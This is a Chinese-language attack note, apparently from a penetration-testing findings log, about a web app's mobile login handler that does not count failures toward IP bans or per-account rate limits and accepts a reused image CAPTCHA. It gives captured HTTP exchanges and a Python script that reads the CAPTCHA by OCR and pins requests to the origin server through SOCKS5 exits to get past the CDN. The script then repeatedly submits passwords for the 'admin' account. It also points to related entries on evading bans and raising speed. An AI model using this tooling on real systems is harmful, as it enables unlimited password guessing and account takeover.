# 7357B 移动端表单 /Mobile/Member/Login：失败不计数、图码可复用

## 0. 一句话
`POST /Mobile/Member/Login` 是一个**独立的非 Ajax 服务端处理器**：口令错误只回
`302 /Mobile/Member/Login?msg=用户名或密码不正确!`（`Content-Length: 0`、无 `Set-Cookie`），
**既不进源 IP 登录失败封禁桶，也不触发按账号限流**；且同一 `tokenSID + code` 可连续复用 ≥12 发、
还能跨处理器复用到 `/Mobile/Member/AjaxLogin`。⇒ 对任一账号可无上限在线猜口令。

## 1. 指纹 / 适用面
- `GET /` → `200`、`Content-Length` **≈7357B**、`Server: nginx/1.18.0 (Ubuntu)`、无 `CF-RAY`（源站直连）。
- 图码 `GET /Free/VCode` → `200`、`image/Jpeg`、**≈1715B**、4 位纯数字；靠 `Set-Cookie: tokenSID=<32hex+10位时间戳>` 绑定会话。
- 同族构建差异大：7747B 的 AjaxLogin 要 RSA-1024/PKCS1v15 密文；7357B 这两个入口都吃**明文口令**，别套错脚本。
- 移动端与 PC 端是两套路由：`/Mobile/Member/Login`、`/Mobile/Member/AjaxLogin`。

## 2. 前置条件
1. 一个尚未进 403 封禁桶、且能直达真源站的出口（`GET /` 200/≈7357B 验活）。本族可用 ORIGIN 直达 SOCKS5 出口。
2. 钉死 SNI/Host 与源站 IP：代理用 `socks5://`，**不要 `socks5h://`**；curl 用 `--resolve` + `--noproxy ""`。
3. 同一 cookie jar 贯穿「取图」与「提交」（`tokenSID` 与图码严格配对）。
4. `ddddocr` 能读 4 位数字图码。

## 3. 请求形态（实测）
```
GET /Free/VCode?_=<rand> HTTP/1.1
Host: <vhost>

HTTP/1.1 200 OK
Content-Type: image/Jpeg
Content-Length: 1715
Set-Cookie: tokenSID=<REDACTED>
```
```
POST /Mobile/Member/Login HTTP/1.1
Host: <vhost>
Cookie: tokenSID=<取图时下发>
Content-Type: application/x-www-form-urlencoded

account=admin&password=<任意错口令>&code=<现解4位>&mfacode=
```
失败响应（图码通过、口令错、**未计数**）：
```
HTTP/1.1 302 Found
Location: /Mobile/Member/Login?msg=%e7%94%a8%e6%88%b7%e5%90%8d%e6%88%96%e5%af%86%e7%a0%81%e4%b8%8d%e6%ad%a3%e7%a1%ae
Content-Length: 0
（无 Set-Cookie）
```
对照通道（同一 Cookie、同一 code）：
```
POST /Mobile/Member/AjaxLogin HTTP/1.1
Host: <vhost>
Cookie: tokenSID=<同上>
Content-Type: application/x-www-form-urlencoded

account=admin&password=<任意错口令>&code=<同上>&mfacode=

HTTP/1.1 200 OK
Content-Length: 49
{"State":-1,"Msg":"用户名或密码不正确!"}
```

注意：`/Mobile/Member/Login` 失败时的 `Location` 是 **`/Mobile/Member/Login?msg=...`**，
与 PC 端 `/Member/Login`（`Location: /?msg=...`）不同，可据此区分两个处理器。

## 4. 判据表
| 现象 | 含义 |
|---|---|
| `302` + Location 含 urlenc「用户名或密码不正确」+ `Content-Length: 0` + 无 Set-Cookie | 图码通过、已比对口令、**本次失败未计数** ← 核心证据 |
| `302` + Location 含 urlenc「请输入正确的验证码」 | 图码/tokenSID 配对失败、已过期或复用超限；先修 cookie jar / OCR |
| `403` 或 body ≈10991~10993B 的封禁页 | 出口已进封禁桶，换出口；此时一切结论作废 |
| `200` + ≈40B 含「登陆过于频繁!」 | 触发了按账号限流，换账号或降速 |
| `200` + 49B `{"State":-1,...}`（AjaxLogin） | 对照通道正常，说明桶存在且出口没进桶 |

## 5. 证明实验设计
单看「12 发没被封」不够，按下面四步做：
1. **基线**：`GET /` → 200/≈7357B，出口可用。
2. **桶存在性**：同出口对 Ajax 通道连投错口令，观察是否 7~9 发后转 403 + ≈10991B 封禁页（证明桶存在）。
3. **通道分叉**：换新出口（或等桶释放）后，只打 `/Mobile/Member/Login` ≥12 发、≥3s/发，
   保持同一 `tokenSID+code` → 全程 302、零 403、零 40B ⇒ 该处理器失败不入桶、不触发按账号限流，且图码可复用。
4. **跨处理器复用**：同一 Cookie + 同一 code 打 `/Mobile/Member/AjaxLogin` → 200/49B 口令错基线
   ⇒ code 未一次性消费，跨处理器亦被接受。

## 6. 脚本
```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
7357B 移动端表单 /Mobile/Member/Login 差分探针
判定：失败是否入源 IP 封禁桶 / 是否触发按账号限流 / 图码 code 可复用次数 / 跨处理器复用

用法：
  python 7357b_mobile_member_login_no_ban_probe.py \
    --base https://<vhost> --ip <源站IP> --proxy socks5://<exit> \
    --user admin --n 12 --interval 3 --cross-handler
"""
import argparse, random, socket, sys, time, urllib.parse

import requests
import urllib3
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

MSG_BAD_CRED = "用户名或密码不正确"
MSG_BAD_CODE = "请输入正确的验证码"
MSG_TOO_FREQ = "登陆过于频繁"
BAN_BODY_MIN = 10000  # 该站封禁页 ≈10991~10993B


def pin_ip(host, ip):
    """把 host 的解析固定到 ip（等效 curl --resolve）。"""
    if not ip:
        return
    orig = socket.getaddrinfo
    def _ga(h, p, *a, **kw):
        return orig(ip if h == host else h, p, *a, **kw)
    socket.getaddrinfo = _ga


def new_session(host, proxy):
    s = requests.Session()
    s.verify = False
    s.headers.update({
        "Host": host,
        "User-Agent": ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
                       "(KHTML, like Gecko) Chrome/120.0 Safari/537.36"),
    })
    if proxy:
        s.proxies = {"http": proxy, "https": proxy}
    return s


def fetch_vcode(s, base):
    r = s.get(base + "/Free/VCode", params={"_": random.random()}, timeout=25)
    raw = r.content
    tok = s.cookies.get("tokenSID", "")
    code = ""
    if raw[:2] == b"\xff\xd8" or raw[:4] == b"\x89PNG":
        import ddddocr
        code = ddddocr.DdddOcr(show_ad=False).classification(raw) or ""
        print(f"[+] vcode {len(raw)}B tokenSID={tok[:8]}... code={code!r}")
    else:
        print(f"[!] 非图片 http={r.status_code} ct={r.headers.get('Content-Type')} len={len(raw)}")
    return code


def post_mobile(s, base, user, pwd, code, ajax=False):
    path = "/Mobile/Member/AjaxLogin" if ajax else "/Mobile/Member/Login"
    headers = {"Content-Type": "application/x-www-form-urlencoded"}
    if ajax:
        headers["X-Requested-With"] = "XMLHttpRequest"
    r = s.post(base + path, params={"_": random.random()},
               data={"account": user, "password": pwd, "code": code, "mfacode": ""},
               headers=headers, timeout=25, allow_redirects=False)
    loc = urllib.parse.unquote(r.headers.get("Location", ""))
    return r, loc


def judge(r, loc):
    """返回 (kind, note)。kind: ok / ok_ajax / badcode / ratelimited / banned / maybe_success / unknown"""
    if r.status_code == 403 or len(r.content) >= BAN_BODY_MIN:
        return "banned", f"403/封禁页({len(r.content)}B) —— 出口已进桶，换出口"
    if r.status_code == 302:
        if MSG_BAD_CRED in loc:
            return "ok", "302 口令错（图码通过、失败未计数）"
        if MSG_BAD_CODE in loc:
            return "badcode", "302 图码未通过（修 cookie jar / OCR / 复用超限）"
        return "maybe_success", f"302 -> {loc}（用自有账号校准成功态）"
    if r.status_code == 200:
        body = r.text[:160]
        if MSG_TOO_FREQ in body:
            return "ratelimited", f"200 触发按账号限流 {body}"
        if '"State":-1' in body or MSG_BAD_CRED in body:
            return "ok_ajax", f"200 口令错基线 {body}"
        return "unknown", f"200 其它 {body}"
    return "unknown", f"http={r.status_code} len={len(r.content)}"


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", required=True, help="https://<vhost>")
    ap.add_argument("--ip", default=None, help="源站 IP（等效 --resolve）")
    ap.add_argument("--proxy", default=None, help="socks5://ip:port（不要 socks5h://）")
    ap.add_argument("--user", default="admin")
    ap.add_argument("--pass", dest="passwd", default="Wrong!Pass_2026")
    ap.add_argument("--n", type=int, default=12, help="同一 tokenSID+code 连发次数")
    ap.add_argument("--interval", type=float, default=3.0)
    ap.add_argument("--cross-handler", action="store_true",
                    help="末尾用同一 code 打 /Mobile/Member/AjaxLogin")
    a = ap.parse_args()

    host = urllib.parse.urlsplit(a.base).hostname
    pin_ip(host, a.ip)

    s = new_session(host, a.proxy)
    r0 = s.get(a.base + "/", timeout=25)
    print(f"[0] 基线 GET / -> {r0.status_code}/{len(r0.content)}B")

    code = fetch_vcode(s, a.base)
    if not code:
        sys.exit("[-] OCR 失败，停止")

    ok = ban = bad = rl = 0
    for i in range(1, a.n + 1):
        r, loc = post_mobile(s, a.base, a.user, a.passwd, code)
        kind, note = judge(r, loc)
        print(f"[{i:02d}] {r.status_code}/{len(r.content)}B {kind}: {note}")
        if kind in ("ok", "ok_ajax"):
            ok += 1
        elif kind == "banned":
            ban += 1
            break
        elif kind == "badcode":
            bad += 1
        elif kind == "ratelimited":
            rl += 1
        time.sleep(a.interval)

    print(f"\n===== /Mobile/Member/Login {a.n} 发：ok={ok} badcode={bad} ratelimited={rl} banned={ban} =====")
    if ban:
        print("[-] 该出口已进桶或通道会封禁，结论不成立，换出口重做")
    elif ok >= max(10, a.n * 0.9):
        print("[+] 失败不入桶（零 403）且未触发按账号限流 —— 图码可复用")

    if a.cross_handler:
        r, loc = post_mobile(s, a.base, a.user, a.passwd, code, ajax=True)
        kind, note = judge(r, loc)
        print(f"[cross] 同 code -> /Mobile/Member/AjaxLogin: {kind}: {note}")
        if kind in ("ok_ajax", "ok"):
            print("[+] 图码 code 跨处理器复用被接受")


if __name__ == "__main__":
    main()
```

## 7. 失败时的常见原因
1. `Location` 恒为「请输入正确的验证码」：cookie jar 没贯穿、`tokenSID` 被中间层重写、图码过期或复用超过上限。
2. `/Free/VCode` 回 HTML 而非 JPEG：Host/SNI 不对，或用了 `socks5h://` 让远端解析域名。
3. 一开始就 403/≈10991B：出口本来就在桶里（封禁页会回显出口 IP/Country），换出口并重做基线。
4. 出现 40B「登陆过于频繁!」：说明打到了按账号限流分支（可能路径/参数写错到了 Ajax 通道），换账号或降速。
5. 302 但 `Content-Length` 非 0：可能被网关改包，先落盘原始报文再判。
6. 任意 302 就当成功：错。必须先用自有账号正向登录校准成功态形态。

## 8. 实测锚点（2026-11-05 19:50–20:05 +08，task#19 / finding 956）
- `GET /` → `200 | 7357B | Server: nginx/1.18.0 (Ubuntu) | 无 CF-RAY`，
  SHA256 `A678F96218A0DBD2C975D21AB59DE9CB220F5E89579EE2B0BAC5841979867307`。
- `GET /Free/VCode` → `200 | 1715B | image/Jpeg`，`Set-Cookie: tokenSID=<REDACTED>`，OCR=6566。
- `POST /Mobile/Member/Login` 同 Cookie + 同 code 连投 **12 发** →
  **12/12** `302 | Content-Length 0 | SHA1(empty)=DA39A3EE5E6B4B0D3255BFEF95601890AFD80709 |`
  `Location: /Mobile/Member/Login?msg=<urlenc 用户名或密码不正确>`，
  零 Set-Cookie、零 403、零 40B「登陆过于频繁!」。
- 对照：同 Cookie + 同 code → `POST /Mobile/Member/AjaxLogin` →
  `200 | 49B | {"State":-1,"Msg":"用户名或密码不正确!"}`（code 跨处理器复用被接受）。

## 9. 与相邻条目的关系
- **id 586**（7357B `/Member/Login`，同一 PC 端处理器族）：证明 PC 表单通道失败不入桶（44 发零 403）。
  本条是其**移动端独立处理器** `/Mobile/Member/Login`，`Location` 前缀不同，并额外证明：
  不触发按账号 40B 限流、同图码可复用 12 发、code 可跨处理器复用。两条互为补充，不可直接替代。
- **id 588**（CF 边缘封禁 vs 源站直连 SOCKS5 整体绕过 + keep-alive 提速）：解决「出口与速率」；本条解决「通道选择」，可叠加使用。
- **id 575 / 592**（同族 7747B）：7747B 的 AjaxLogin 需 RSA-1024/PKCS1v15 密文，不要套用本条的明文口令脚本。